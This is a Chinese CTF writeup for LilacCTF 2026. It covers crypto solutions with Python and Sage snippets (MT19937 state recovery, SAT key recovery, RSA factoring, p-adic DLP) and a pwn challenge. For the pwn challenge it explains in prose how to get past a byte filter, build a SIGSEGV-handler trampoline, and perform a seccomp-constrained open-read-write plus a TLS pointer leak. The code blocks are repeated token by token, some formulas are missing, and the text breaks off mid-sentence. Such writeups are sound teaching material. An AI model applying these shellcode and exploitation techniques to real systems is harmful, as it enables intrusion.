<!-- 来源：https://i.cauchy.top/2026/01/xctf-lilac-writeup/ ｜ 抓取：2026-10-13 17:44 ｜ 发布：2026-01-26 -->
# XCTF Lilac 2026 Writeup

> 赛事：LilacCTF2026 ｜ 方向：pwn ｜ 原文：https://i.cauchy.top/2026/01/xctf-lilac-writeup/
> 发布日期：2026-01-26 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

整理版汇总：按仓库内文档与脚本串主线，每题只保留关键思路和 exp 核心片段（截图已脱敏）。

整理说明
本文按仓库内文档与脚本整理，每题只保留解题主线与 exp 核心片段。
文中用 HOST:PORT 代替真实地址，flag 统一写为 LilacCTF{...} ，不包含外链 URL 与真实 IP。

## Crypto

这一组主要是结构化密码/伪随机/代数环等题：优先从题目脚本里找“可逆结构”或“信息泄露面”，再把它落地成可复现脚本。

### BootsTrapping

题目是 Microsoft SEAL CKKS。

仓库给了生成端 C++ 与两份密文文件。
明文把 flag 每个 byte 映射成 double，写进 CKKS 向量前若干槽位。
剩余槽位固定写 0.5，用作 decode 校验与误差参照。

参数与明文布局在 chall.cpp 里写死。
poly_modulus_degree 为 4096。
coeff_modulus 为三段 30-bit。
scale 取 2 的 20 次方。
明文向量长度固定为 50。

ciphertext_mask.dat 对应全零向量的加密。
生成端把它同态加到目标密文上。
离线可以做一次同态相减，把 mask 去掉，得到等价密文。

仓库没有解密端私钥，也没有远端交互面。
这题在当前材料下只能做结构核对与后续解密准备。

可复核检查点。
读取两份密文并比较 parms_id 与 scale，确认处在同一参数层级。
做同态相减后保存结果，确认序列化大小与多项式个数合理。
如果后续拿到同参数 decrypt 环境，可按 decode 值乘 256 再四舍五入恢复字节。

源码里明文槽位布局与参数设置的关键片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16
```

| EncryptionParameters parms ( scheme_type :: ckks ); size_t n = 4096 ; parms . set_poly_modulus_degree ( n ); parms . set_coeff_modulus ( CoeffModulus :: Create ( n , { 30 , 30 , 30 })); double scale = pow ( 2.0 , 20 ); vector < double > input ; for ( size_t i = 0 ; i < flag . size (); i ++ ) { input . push_back ( 1.0 * flag [ i ] / 256 ); } for ( size_t i = flag . size (); i < 50 ; i ++ ) { input . push_back ( 0.5 ); } encoder . encode ( input , scale , pt_init ); encryptor . encrypt ( pt_init , ct ); |

```
EncryptionParameters
 
parms
(
scheme_type
::
ckks
);

size_t
 
n
 
=
 
4096
;

parms
.
set_poly_modulus_degree
(
n
);

parms
.
set_coeff_modulus
(
CoeffModulus
::
Create
(
n
,
 
{
30
,
 
30
,
 
30
}));

double
 
scale
 
=
 
pow
(
2.0
,
 
20
);

vector
<
double
>
 
input
;

for
 
(
size_t
 
i
 
=
 
0
;
 
i
 
<
 
flag
.
size
();
 
i
++
)
 
{

 
input
.
push_back
(
1.0
 
*
 
flag
[
i
]
 
/
 
256
);

}

for
 
(
size_t
 
i
 
=
 
flag
.
size
();
 
i
 
<
 
50
;
 
i
++
)
 
{

 
input
.
push_back
(
0.5
);

}

encoder
.
encode
(
input
,
 
scale
,
 
pt_init
);

encryptor
.
encrypt
(
pt_init
,
 
ct
);
```

来源： crypto/BootsTrapping/bootsTrap/chall.cpp 、 crypto/BootsTrapping/ciphertext.dat 、 crypto/BootsTrapping/ciphertext_mask.dat

### Noisy-Forest

密文是一段含大量 CJK 字符的长文本。
每个可控位置由 MT19937 生成一个 bit。
bit 为 0 时密文等于明文。
bit 为 1 时密文等于明文加固定偏移。

加密规则在 crypto/Noisy-Forest/chall/chall.py 里很直白。
只有 CJK 字符参与按位控制。
每个可控位置消耗一个 bit。
偏移常量在解题脚本里固定为 STEP = 9997 。

关键点不是统计偏移，而是恢复 MT19937 内部状态。
MT19937 每次输出一个 32-bit word。
拿到连续 624 个输出 word 以后，可以通过 untemper 逆回内部 state。
所以需要一段足够长且可信的明文前缀来反推出 bitstream。

仓库的做法是先把前缀修出来，再让 MT 补全全文。
材料分散在多个 plain_*.txt 。
先用语义和常见字形把前几段对齐。
再用脚本逐字符核对。
每个 CJK 位的差值只允许是 0 或 STEP。
一旦出现别的差值，就说明前缀在该处仍有错字。

从前缀导出 MT 输出的流程可以按数据流理解。
逐位比较前缀和密文。
差值为 0 记为 0。
差值为 STEP 记为 1。
把得到的 bitstream 每 32 位切成 word。
对每个 word 做 untemper。
得到 624 个 state word 以后就能继续扩展输出。

可控位的判定需要更稳一点。
解密阶段不能只看字符是否为 CJK。
还要判断密文减去 STEP 是否仍是 CJK。
这样才能在不知道明文的情况下统计可控位数量，并生成足够长的 bitstream。

生成全量 bitstream 后解密就只剩按位分支。
bit 为 0 输出密文本身。
bit 为 1 输出密文减 STEP。
非可控位保持原样。

健壮性校验也在脚本里做了。
非 CJK 字符位要求前缀与密文严格相等。
前缀 bit 数必须达到 624 乘 32。
解出的全文会反向校验前缀一致性，避免对齐错误导致后续全错。

提交方式是对恢复的全文做 sha256，再按题目格式提交 LilacCTF{...} 。
复现建议直接跑仓库脚本。 python3 crypto/Noisy-Forest/solve.py --cipher crypto/Noisy-Forest/chall/ciphertext.txt --prefix crypto/Noisy-Forest/plain_final.txt --out crypto/Noisy-Forest/recovered_full.txt

加密关系可以写成下面的式子。

exp 核心是 untemper 还原 MT state，片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22
```

| STEP = 9997 def untemper ( y ): y &= 0xFFFFFFFF y = unshift_right_xor ( y , 18 ) y = unshift_left_xor_mask ( y , 15 , 0xEFC60000 ) y = unshift_left_xor_mask ( y , 7 , 0x9D2C5680 ) y = unshift_right_xor ( y , 11 ) return y & 0xFFFFFFFF prefix_bits = bits_from_known_prefix ( cipher , prefix )[: 624 * 32 ] words = [ int ( prefix_bits [ i : i + 32 ], 2 ) for i in range ( 0 , 624 * 32 , 32 )] state = [ untemper ( w ) for w in words ] mt = MT19937 ( state ) total_bits = consumed_bits ( cipher ) total_words = ( total_bits + 31 ) // 32 for _ in range ( total_words - 624 ): words . append ( mt . extract_u32 ()) bitstream = ( '' . join ( f " { w : 032b } " for w in words ))[: total_bits ] plain = decode ( cipher , bitstream ) |

```
STEP
 
=
 
9997

def
 
untemper
(
y
):

 
y
 
&=
 
0xFFFFFFFF

 
y
 
=
 
unshift_right_xor
(
y
,
 
18
)

 
y
 
=
 
unshift_left_xor_mask
(
y
,
 
15
,
 
0xEFC60000
)

 
y
 
=
 
unshift_left_xor_mask
(
y
,
 
7
,
 
0x9D2C5680
)

 
y
 
=
 
unshift_right_xor
(
y
,
 
11
)

 
return
 
y
 
&
 
0xFFFFFFFF

prefix_bits
 
=
 
bits_from_known_prefix
(
cipher
,
 
prefix
)[:
 
624
 
*
 
32
]

words
 
=
 
[
int
(
prefix_bits
[
i
 
:
 
i
 
+
 
32
],
 
2
)
 
for
 
i
 
in
 
range
(
0
,
 
624
 
*
 
32
,
 
32
)]

state
 
=
 
[
untemper
(
w
)
 
for
 
w
 
in
 
words
]

mt
 
=
 
MT19937
(
state
)

total_bits
 
=
 
consumed_bits
(
cipher
)

total_words
 
=
 
(
total_bits
 
+
 
31
)
 
//
 
32

for
 
_
 
in
 
range
(
total_words
 
-
 
624
):

 
words
.
append
(
mt
.
extract_u32
())

bitstream
 
=
 
(
''
.
join
(
f
"
{
w
:
032b
}
"
 
for
 
w
 
in
 
words
))[:
total_bits
]

plain
 
=
 
decode
(
cipher
,
 
bitstream
)
```

来源： crypto/Noisy-Forest/solve.py 、 crypto/Noisy-Forest/chall/chall.py 、 crypto/Noisy-Forest/plain_final.txt

### myBlock

服务端随机生成 8 轮子密钥，每轮 16-bit。
先给出若干组明文对和密文对当作 oracle。
随后给出密钥的 sha3_256。
最后要求你提交完整密钥字节串，校验通过才会输出 flag。

交互在 crypto/myBlock/chall.py 里。
先输入 nums，要求 nums 小于 675。
服务端输出两行列表。
第一行是 nums 个明文对，每个元素是两个 16-bit。
第二行是对应密文对。
接着输出 sha3_256 的十六进制。
你提交密钥十六进制，服务端做等值校验。

轮函数在 crypto/myBlock/cipher.py 。
结构是 8 轮 Feistel。
每轮用左半 L 和子密钥 k。
先算 L xor k。
再做有限域上的三次幂，也就是 cube。
把 cube 输出异或进右半 R。
再交换左右半进入下一轮。

有限域是 GF 2 的 16 次扩域。
乘法按不可约多项式约化，常量是 0x1002D，约化时只保留低 16 位。
cube 就是 x 的三次幂。

cube 在这个域上不是置换。
对某些非零元素会有多个立方根。
样本太少时可能出现多组子密钥同时满足约束。
题目给了 sha3_256 用来做唯一性筛选。
脚本会在求解后用该哈希做一致性校验。

思路是把轮函数写成布尔约束再交给求解器。
xor 在比特层面是线性的。
有限域乘法在 GF 2 上是双线性组合。
cube 等价于一次乘法加一次平方再乘，所以整体可以写成二次形式。
每一组明文对和密文对都会给出一组二次约束。
样本足够时可以把 8 个 16-bit 子密钥解出来。

crypto/myBlock/solve.py 实现了 SAT 和 SMT 两条路。
SAT 收敛快，依赖 python-sat。
Z3 bit-vector 更直观，但可能更吃时间。
不稳定时优先加样本，减少超时重试。

复现直接跑脚本。 python3 crypto/myBlock/solve.py --host <host> --port <port> --nums 120 --backend sat

轮函数的更新关系如下。

exp 里先实现域乘与立方，片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26
```

| POLY = 0x002D def gf_mul ( a , b ): res = 0 for _ in range ( 16 ): if b & 1 : res ^= a b >>= 1 carry = a & 0x8000 a = ( a << 1 ) & 0xFFFF if carry : a ^= POLY return res def gf_cube ( x ): return gf_mul ( gf_mul ( x , x ), x ) CUBE_LIN = [ gf_cube ( 1 << i ) for i in range ( 16 )] CUBE_QUAD = [[ 0 ] * 16 for _ in range ( 16 )] for i in range ( 16 ): for j in range ( i + 1 , 16 ): CUBE_QUAD [ i ][ j ] = gf_cube (( 1 << i ) | ( 1 << j )) ^ CUBE_LIN [ i ] ^ CUBE_LIN [ j ] def enc_round ( L , R , k ): t = gf_cube ( L ^ k ) return R ^ t , L |

```
POLY
 
=
 
0x002D

def
 
gf_mul
(
a
,
 
b
):

 
res
 
=
 
0

 
for
 
_
 
in
 
range
(
16
):

 
if
 
b
 
&
 
1
:

 
res
 
^=
 
a

 
b
 
>>=
 
1

 
carry
 
=
 
a
 
&
 
0x8000

 
a
 
=
 
(
a
 
<<
 
1
)
 
&
 
0xFFFF

 
if
 
carry
:

 
a
 
^=
 
POLY

 
return
 
res

def
 
gf_cube
(
x
):

 
return
 
gf_mul
(
gf_mul
(
x
,
 
x
),
 
x
)

CUBE_LIN
 
=
 
[
gf_cube
(
1
 
<<
 
i
)
 
for
 
i
 
in
 
range
(
16
)]

CUBE_QUAD
 
=
 
[[
0
]
 
*
 
16
 
for
 
_
 
in
 
range
(
16
)]

for
 
i
 
in
 
range
(
16
):

 
for
 
j
 
in
 
range
(
i
 
+
 
1
,
 
16
):

 
CUBE_QUAD
[
i
][
j
]
 
=
 
gf_cube
((
1
 
<<
 
i
)
 
|
 
(
1
 
<<
 
j
))
 
^
 
CUBE_LIN
[
i
]
 
^
 
CUBE_LIN
[
j
]

def
 
enc_round
(
L
,
 
R
,
 
k
):

 
t
 
=
 
gf_cube
(
L
 
^
 
k
)

 
return
 
R
 
^
 
t
,
 
L
```

来源： crypto/myBlock/chall.py 、 crypto/myBlock/cipher.py 、 crypto/myBlock/solve.py

### myRSA

这题是三素数 RSA，指数 65537。
p 和 q 由同一个隐藏整数 pp 生成。
题面还给了一个受限平方根 oracle。
oracle 只接受很小范围的输入。
只有当输入在 p q r 上都是二次剩余时才返回平方根。
否则返回固定拒绝提示。
目标是恢复私钥并解密得到 LilacCTF{...} 。

oracle 的具体行为可以按下面方式理解。
输入 x 必须落在给定的很小区间内，且 x 不能是完全平方。
如果 x 同时是 p q r 的二次剩余，则服务端返回一个 y，使得

y 是分别对 p q r 开方后做 CRT 合并的结果。
否则服务端返回拒绝符号，不提供更多信息。

题面给了两个备份入口，但两边输出的 n 与密文完全一致。
因此不存在跨实例做 gcd 的捷径，信息量只来自这一个固定实例的 oracle。

p q 的结构在 crypto/myRSA/chall.py 和 crypto/myRSA/myRSA.md 里推导得很清楚。
令 t 等于 pp 加 2。
p 和 q 都能写成 t 的二次多项式。
进一步可以得到 pq 的四次形式。
还可以引入一个整数 x，把 pq 和 x 串成恒等式。
一旦拿到 pq，就能还原 t。
随后直接恢复 p 和 q，再用 n 除以 pq 得到 r。

把分解转成等式约束更好下手。
定义 x 等于 p 加 q 再减 1。
由结构恒等式得到 x 的平方加 3 等于 4 倍 pq。
又因为 n 等于 p 乘 q 乘 r，可以写出 r 和 x 的整数等式。
解题等价为寻找满足该等式的一对 x 和 r。
同时 x 的形式必须来自 t 的平方。

这一题还有两条很强的结构性过滤条件，能显著收敛搜索空间。
第一条来自 3 的整除性。
若 t 在模 3 下不是 0，则 p 或 q 会被 3 整除，这与三素数结构冲突。
因此必须有

令 u 等于 t 的平方，则有

并且 u 除以 9 仍是完全平方。

第二条来自模 3 的剩余类。
在 t 可被 3 整除的前提下，p 与 q 都满足

从而 pq 也满足 pq 同余 1。
而 n 同余 2，因此必然有

这条结论可以用来指导格参数选择与枚举过滤。

oracle 的信息量有限。
可查询输入范围小，样本数也小。
oracle 本质上编码了三条 Legendre 符号信息，但只给二值结果。 crypto/myRSA/myRSA.md 记录了对候选输入的 Jacobi 符号分布与返回情况。
这些观测可用来推断 r 的同余性质，并指导后续建模。

在这一小段区间里，往往只有极少数 x 会被 oracle 接受并返回根。
如果拿到一个可用的 y，就能把它当作校验点，验证本地模拟与后续推导没有写错。
例如把 x 写成一个明显的平方因子乘积，再对 y 做对应的缩放，可把问题规约到更小的 x 上。

仓库里的解题路线还没有闭环，更多是进度记录。
有双变量格的路线，变量可以选 t r 或 x r 或 u r。
其中 u 可以取 t 的平方，并用模 9 的结构做过滤。
也有更保守的单变量 hidden divisor 路线，用来先卡出 r。
还有 ecm 路线，先从 n 找到任意一个因子，再用 p q 的结构补齐剩余因子。

脚本分工在 crypto/myRSA/ 目录下比较清晰。 solve_tr.py 在 t 与 r 上建二元格。 solve_hm.py 在 x 与 r 上建二元格。 solve_ur.py 在 u 与 r 上建二元格，并显式加入模 9 过滤。 solve_uni.py 走单变量 hidden divisor 思路，尝试先把 r 卡出来。 solve_ecm.py 调用 ECM 先找任一因子，再走结构恢复剩余因子。 sweep_lll.py 对格参数做轻量 sweep，并带资源监控用于防止爆内存。

复现与继续推进建议先做两类复核。
确认 oracle 的真实行为与本地模拟一致。
确认 n 的规模与 r 的 bit 长度范围，否则格参数很难选。

结构等式整理如下。

脚本里常用的复核片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32
```

| from math import isqrt def is_square ( n ): if n < 0 : return None s = isqrt ( n ) return s if s * s == n else None def recover_from_divisor ( n , d ): if d <= 1 or n % d != 0 : return None pq = n // d s = is_square ( 4 * pq - 3 ) if s is None or ( s & 1 ) == 0 : return None t2 = ( s - 1 ) // 2 t = is_square ( t2 ) if t is None : return None p = t * t - t + 1 q = t * t + t + 1 if n % ( p * q ) != 0 : return None r = n // ( p * q ) return p , q , r def u_filter ( u ): if u % 9 != 0 : return False return is_square ( u // 9 ) is not None |

```
from
 
math
 
import
 
isqrt

def
 
is_square
(
n
):

 
if
 
n
 
<
 
0
:

 
return
 
None

 
s
 
=
 
isqrt
(
n
)

 
return
 
s
 
if
 
s
 
*
 
s
 
==
 
n
 
else
 
None

def
 
recover_from_divisor
(
n
,
 
d
):

 
if
 
d
 
<=
 
1
 
or
 
n
 
%
 
d
 
!=
 
0
:

 
return
 
None

 
pq
 
=
 
n
 
//
 
d

 
s
 
=
 
is_square
(
4
 
*
 
pq
 
-
 
3
)

 
if
 
s
 
is
 
None
 
or
 
(
s
 
&
 
1
)
 
==
 
0
:

 
return
 
None

 
t2
 
=
 
(
s
 
-
 
1
)
 
//
 
2

 
t
 
=
 
is_square
(
t2
)

 
if
 
t
 
is
 
None
:

 
return
 
None

 
p
 
=
 
t
 
*
 
t
 
-
 
t
 
+
 
1

 
q
 
=
 
t
 
*
 
t
 
+
 
t
 
+
 
1

 
if
 
n
 
%
 
(
p
 
*
 
q
)
 
!=
 
0
:

 
return
 
None

 
r
 
=
 
n
 
//
 
(
p
 
*
 
q
)

 
return
 
p
,
 
q
,
 
r

def
 
u_filter
(
u
):

 
if
 
u
 
%
 
9
 
!=
 
0
:

 
return
 
False

 
return
 
is_square
(
u
 
//
 
9
)
 
is
 
not
 
None
```

来源：主： crypto/myRSA/myRSA.md ；补： crypto/myRSA/chall.py 、 crypto/myRSA/solve_*.py

### nestDLP

题目概览：在嵌套多项式商环里给出大量环元素输出，等价于生成元 $g$ 的幂 $g^{e_i}$。
指数满足 $e_i = m \oplus \mathrm{pad}_i$，并且 $\mathrm{pad}_i$ 的汉明重量固定。
目标是恢复 $m$ 并按题目格式提交 LilacCTF{...} 。

#### 题面数据与难点

题面给出一个 384 bit 素数 $p$。
给出 384 个环元素样本，样本都来自同一生成元 $g$ 的幂。
离散对数发生在嵌套商环里，直接求解几乎不可做，因此必须先把环降到可操作的数环。

#### 降维同态到 Z mod p^3

按 crypto/nestDLP/nestDLP.md 的描述，环的系数在 $\mathbb Z/p^3\mathbb Z$ 上。
在该系数环上构造二元多项式环，再按两个多项式关系取商，记为 $f_1,f_2$。
如果能找到一组 $x_0,y_0$ 使得

就得到一个评价同态，把环元素中出现的 $x,y$ 代入为 $x_0,y_0$，
从而把环元素映射为 $\mathbb Z/p^3\mathbb Z$ 里的普通数。
这样每个样本 $g^{e_i}$ 都落到模 $p^3$ 的乘法群里。

crypto/nestDLP/solve.py 的做法是 Groebner 消元配合 Hensel lift。
先对理想取 Groebner 基并消元，得到只含 $y$ 的多项式 $F$，次数为 25。
在模 $p$ 下分解 $F$，挑一个一次因子得到 $y_0 \bmod p$。
这一根必须是简单根，否则导数在模 $p$ 下不可逆，Newton 迭代无法提升。
随后把 $y_0$ 从模 $p$ 提升到模 $p^3$，再用回代关系求出 $x_0 \bmod p^3$。

脚本在 lift 后会做可用性检查。
一类检查是映射值是否带 $p$ 因子，防止落到非单位元导致后续对数不可用。
另一类检查是后续需要的逆元是否存在，用来排除选错分量的情况。
如果 lift 选到了不合适的分量，映射后的 $g$ 可能不在单位群里，
后续把它推入主单位群时会出现不可逆的中间量，log 近似也就无法使用。
脚本会对不同候选根重复尝试，
最终只保留能完成映射与求逆的那一支。

#### 用 p-adic log 求出指数

把 $g$ 与样本映射到 $\mathbb Z/p^3\mathbb Z$ 后仍是幂关系。
关键是把它推入主单位群，使乘法可用对数同态转成加法。

脚本选取 $n=p^{22}-1$。
直觉是让 $g^n \equiv 1 \pmod p$，从而 $g^n$ 落在 $1+p\mathbb Z$ 里。
这与消元多项式在模 $p$ 下包含一个 22 次分量的结构相匹配。

设 $h=g^n$，写成 $h=1+u$，其中 $u$ 可被 $p$ 整除。
在模 $p^3$ 下可以用截断展开

对每个样本重复相同操作，得到对数值后做一次模 $p^2$ 的除法，
即可得到 $e_i \bmod p^2$。
题目里 $m$ 的位数小于 $p^2$ 的位数，因此该值就是完整的 $e_i$。

#### 固定汉明重量恢复 m

对每个样本都有 $e_i = m \oplus \mathrm{pad}_i$，并且 $\mathrm{wt}[\mathrm{pad}_i]$ 是常数 $w$。
等价写法是对所有 $i$ 都满足 $\mathrm{wt}[m\oplus e_i]=w$。

把 $m$ 的每一位建模为布尔变量。
对固定的 $e_i$，每一位的贡献只有两种。
当该位为 0 时贡献是 $m$ 的该位。
当该位为 1 时贡献是 $1-m$ 的该位。
把 384 条约束加起来得到一组布尔线性方程。

crypto/nestDLP/solve_z3.py 用 OR-Tools CP-SAT 求解。
脚本按大端编号 bit，再按 8 bit 组合成字节并加可打印约束，用于收敛与去歧义。
求解后对全部样本再做一次重量复核，确认每个 $\mathrm{wt}[m\oplus e_i]$ 都等于 $w$。

复现链路是先在 Sage 环境运行 crypto/nestDLP/solve.py 生成 exps.json ，
再用系统 python3 运行 crypto/nestDLP/solve_z3.py exps.json 做布尔求解。
若本机缺 ortools，需要先补齐依赖再执行求解阶段。

截断展开式如下。

Sage 阶段的关键代码片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17
```

| mod = p ** 3 p2 = p ** 2 n = p ** 22 - 1 inv2 = Zmod ( mod )( 2 ) ** ( - 1 ) def log1p ( u ): return u - ( u * u ) * inv2 h = g0 ** n v = log1p ( h - 1 ) v1 = ( int ( v ) // p ) % p2 inv_v1 = pow ( v1 , - 1 , p2 ) he = ge0 ** n w = log1p ( he - 1 ) w1 = ( int ( w ) // p ) % p2 e = ( w1 * inv_v1 ) % p2 |

```
mod
 
=
 
p
 
**
 
3

p2
 
=
 
p
 
**
 
2

n
 
=
 
p
 
**
 
22
 
-
 
1

inv2
 
=
 
Zmod
(
mod
)(
2
)
 
**
 
(
-
1
)

def
 
log1p
(
u
):

 
return
 
u
 
-
 
(
u
 
*
 
u
)
 
*
 
inv2

h
 
=
 
g0
 
**
 
n

v
 
=
 
log1p
(
h
 
-
 
1
)

v1
 
=
 
(
int
(
v
)
 
//
 
p
)
 
%
 
p2

inv_v1
 
=
 
pow
(
v1
,
 
-
1
,
 
p2
)

he
 
=
 
ge0
 
**
 
n

w
 
=
 
log1p
(
he
 
-
 
1
)

w1
 
=
 
(
int
(
w
)
 
//
 
p
)
 
%
 
p2

e
 
=
 
(
w1
 
*
 
inv_v1
)
 
%
 
p2
```

来源： crypto/nestDLP/nestDLP.md 、 crypto/nestDLP/solve.py 、 crypto/nestDLP/solve_z3.py

## Pwn

这一组强调从入口约束推导可控原语，再把原语串成稳定闭环。整理版会尽量写清楚环境限制、关键偏移来由与复现路径，避免只写一句话结论。

### bytezoo

题目概览：输入被读入一页可执行 code 页，但读入区要过逐字节频次校验。
程序在页尾补上两字节 syscall ，且这两字节不参与校验。
阶段一无法直接写出 syscall 指令字节，只能靠跳转到页尾触发系统调用。
进程启用 seccomp，整体目标是 ORW 并把结果写到标准输出。

#### 环境与约束

程序映射两页，一页 code，一页 stack，随后把 code 页设为 RX 并跳转执行。
读入长度为 0xffe，读入前 code 页被预填充 NOP，形成可用的滑行区。
映射地址来自 16 bit 随机数左移 12，始终页对齐并落在低地址区，
因此构造指针时经常只写低 32 位即可生效。

寄存器与栈同样是硬约束。
RSP 初始接近新栈页尾，只有一页栈空间，
临时结构体与缓冲区需要下移，避免跨页读写导致异常。
其余寄存器并非全零，阶段一里常见的清零写法会浪费字节预算。

#### 程序执行链路

服务端启动后先安装 seccomp。
在 warmup 版本里它更偏向禁用 exec 与 ptrace 一类调用，
交互 shell 没有意义，最终都要落回 ORW。

随后程序用 MAP_FIXED 映射两页内存。
一页作为 code，初始权限为 RWX。
一页作为 stack，初始权限为 RW。
映射地址来自 16 bit 随机数左移 12，
因此地址始终页对齐并落在低地址区。
如果映射地址撞上已有映射，mmap 会失败并直接退出。

映射完成后 code 页会被填充为 0x90。
这片 NOP 不是我们写进去的，
但可以当作滑行区使用。
程序还会把 syscall 写在 code 页末尾，
偏移为 0xffe。

接着从标准输入读取 0xffe 字节到 code 页起始处，
然后对读入部分做频次校验。
校验通过后执行 mprotect 把 code 页改为 RX，
再把 rsp 切到新栈页顶部并跳转进入 code。

#### stage1 初始状态

进入 stage1 时 RAX 指向 code 基址。
程序用 jmp rax 进入我们代码，所以这一点很稳定。
RSP 指向 stack 基址加 0xff8，并且栈页被清零。
其余通用寄存器会被写成同一个非零常量，
很多依赖寄存器初值为 0 的模板无法直接套用。

#### 字节频次规则

对每个字节 $b$，允许次数等于高半字节与低半字节的较小值。
包含 0 半字节的字节完全禁止，换行字节也会直接触发校验失败。 syscall 的 0x0f 与 0x05 含 0 半字节，所以阶段一不可能出现。

页尾两字节由程序写入且不参与校验，因此它成了唯一稳定的 syscall 源。
允许次数总和约为 1240，远小于 0xffe，
阶段一只能搭建跳板并上二阶段，而不可能塞进完整解题逻辑。

允许次数写成公式更直观。

校验等价于对所有字节 $b$ 满足 $\mathrm{cnt}[b]\le \mathrm{allow}[b]$。
这条规则让字节预算变得非常硬。
像 0xff 最多 15 次。
0xee 最多 14 次。
0xdd 最多 13 次。
我用 pwn/bytezoo/bytezoo_tools.py 做频次统计，
在本地先把 payload 的可行性判掉，再去跑远端。
校验只覆盖 read 实际读入的 0xffe 字节。
页尾 syscall 由程序写入，不在校验范围内。
这个细节决定阶段一只能靠跳到页尾来获得系统调用原语。

频次规则带来的一个直观后果是 NOP 字节不可用。
0x90 含 0 半字节，因此在读入区完全禁止。
但 code 页读入前被预填充 NOP，
只要把控制流跳到读入区之后，
就能利用这些 NOP 滑到页尾 syscall 。

交互上也有一个固定坑。
sendline 会附带换行 0x0a，
换行属于禁用字节，发包必须使用 send 原始 bytes。

#### 预期解 SIGSEGV trampoline

预期链路利用一个很稳定的时序点。
控制流滑到页尾触发 syscall 后，返回取指越界会触发 SIGSEGV。
把这次崩溃改造成可控跳转，就能把多次系统调用拆成多段阶段并反复进入。

SIGSEGV 的触发点并不依赖概率。 syscall 位于 code 基址加 0xffe。
执行完 syscall 后 RIP 会指向下一条指令，
也就是 code 基址加 0x1000。
code 只映射一页，下一页一定不存在，
因此取指必然触发 SIGSEGV。

我把整体链路拆成三段系统调用。
第一段用 rt_sigaction 安装 SIGSEGV handler 与 restorer。
第二段用 mprotect 把 code 页改回可写可执行，为二阶段写入做准备。
第三段用 read 把二阶段读入到选定偏移，并把执行流切到二阶段。
每一段都通过一次 SIGSEGV 回跳把控制权交回到下一段入口。

阶段一先调用 rt_sigaction 安装 SIGSEGV handler。
handler 需要拿到 ucontext 指针，因此 flags 必须包含 SA_SIGINFO 。
为了在返回时走 rt_sigreturn ，同时需要 SA_RESTORER 并提供 restorer 指针。
sigsetsize 必须是 8，否则内核会直接返回 EINVAL。

sigaction 结构体我放在新栈上。
新栈页初始化为全零，未写字段天然为 0。
我只关心三个字段。
handler 指针指向 code 页内的 handler。
flags 同时包含 SA_SIGINFO 与 SA_RESTORER。
restorer 指针指向 code 页内的 restorer。
mask 保持为 0 即可。

rt_sigaction 的第四个参数通过 r10 传入。
这一点和常见的前三参不同。
如果 r10 没写成 8，内核会直接拒绝。
flags 常见取值是 0x04000004 ，
写入时只需要确保关键字节落到位。

handler 的工作尽量小。
它只定位 ucontext 里保存的 RIP 槽位，把该槽位改成下一段入口地址。
随后把执行权交给 restorer。
restorer 把 rax 置为 rt_sigreturn 的系统调用号，
再滑到页尾 syscall ，让内核按修改后的上下文恢复继续执行。

这里我用 RBP 当作下一跳寄存器。
每一段准备 syscall 之前都会把 RBP 置为下一段入口。
handler 只需要把 ucontext 里的 RIP 改成 ucontext 里的 RBP，
就完成一次跳转而不需要额外计算地址。
低地址映射让这个技巧更省字节，
很多地方只写低 32 位地址就够用。

从工程视角看，有两个细节最省字节。
mprotect 的长度可以取 1，内核会页对齐向上覆盖整页。
映射地址落在低地址区，sigaction 结构体里的指针字段常只写低 32 位即可。

NOP sled 也是可利用的固定资源。
读入区不能出现 NOP 字节，但读入区之外仍保留程序预填充的 NOP，
把跳转落点放在后半页，用滑行可以更稳定地触发页尾 syscall 。

#### 内存布局

两页在利用中更像两个固定容器，规划清楚会更稳。

| 1 2 3 4 5 6 7 8 |

```
1

2

3

4

5

6

7

8
```

| code page 0x0000 stage1 payload 读入区 0xffe bytes 0x0xxx NOP sled 程序预填充的滑行区 0x0ffe syscall 程序写入且不参与频次校验 stack page 0x0000 sigaction 结构体与临时缓冲区 0x0f00 初始 rsp 近页尾 |

```
code page

 0x0000 stage1 payload 读入区 0xffe bytes

 0x0xxx NOP sled 程序预填充的滑行区

 0x0ffe syscall 程序写入且不参与频次校验

stack page

 0x0000 sigaction 结构体与临时缓冲区

 0x0f00 初始 rsp 近页尾
```

#### 二阶段 ORW 与输出

二阶段只做 ORW，重点是规避栈页跨页与自覆盖。
我会先把 rsp 下移一段固定距离，再把 buffer 放在页内区域。
读入位置也会避开页尾 syscall 与阶段一仍可能执行到的路径，留出足够偏移。

二阶段不再经过字节频次校验，
因此可以用常规 shellcode 写法，包括 0x00 与 0x90。
open 的路径我直接在栈上拼出 /flag ，
read 的 buffer 也放在同一页栈内，避免跨页。
如果输出只有一小段，通常是 read 的长度过大，
或是 buffer 离页尾太近导致跨页。
这一类问题优先通过调整 rsp 下移量与 read 长度解决。

#### 非预期 vsyscall 路线

部分环境会保留固定的 vsyscall 页。
在某些配置下，该页的行为接近 syscall ret ，
可以当作现成 gadget 来拼系统调用链。

这条路线最大的问题是线上不稳定。
vsyscall 的行为取决于内核配置，
常见模式是 emulate 或 none。
在不可用模式下相关地址不可执行，
payload 会直接崩溃。
因此我只把它当作本地对照思路，
提交版仍以 SIGSEGV trampoline 与 FS 泄露两条路线为准。

#### warmup 的 FS 泄露路线

warmup 环境里 FS base 没被清零。
FS 指向 TLS，TLS 里常能取到落在 libc 映射内的指针。
stage1 虽然不能直接写 syscall 字节，
但可以做任意内存读，因此先把这个指针读出来。

拿到 libc 内部指针后先做页对齐，
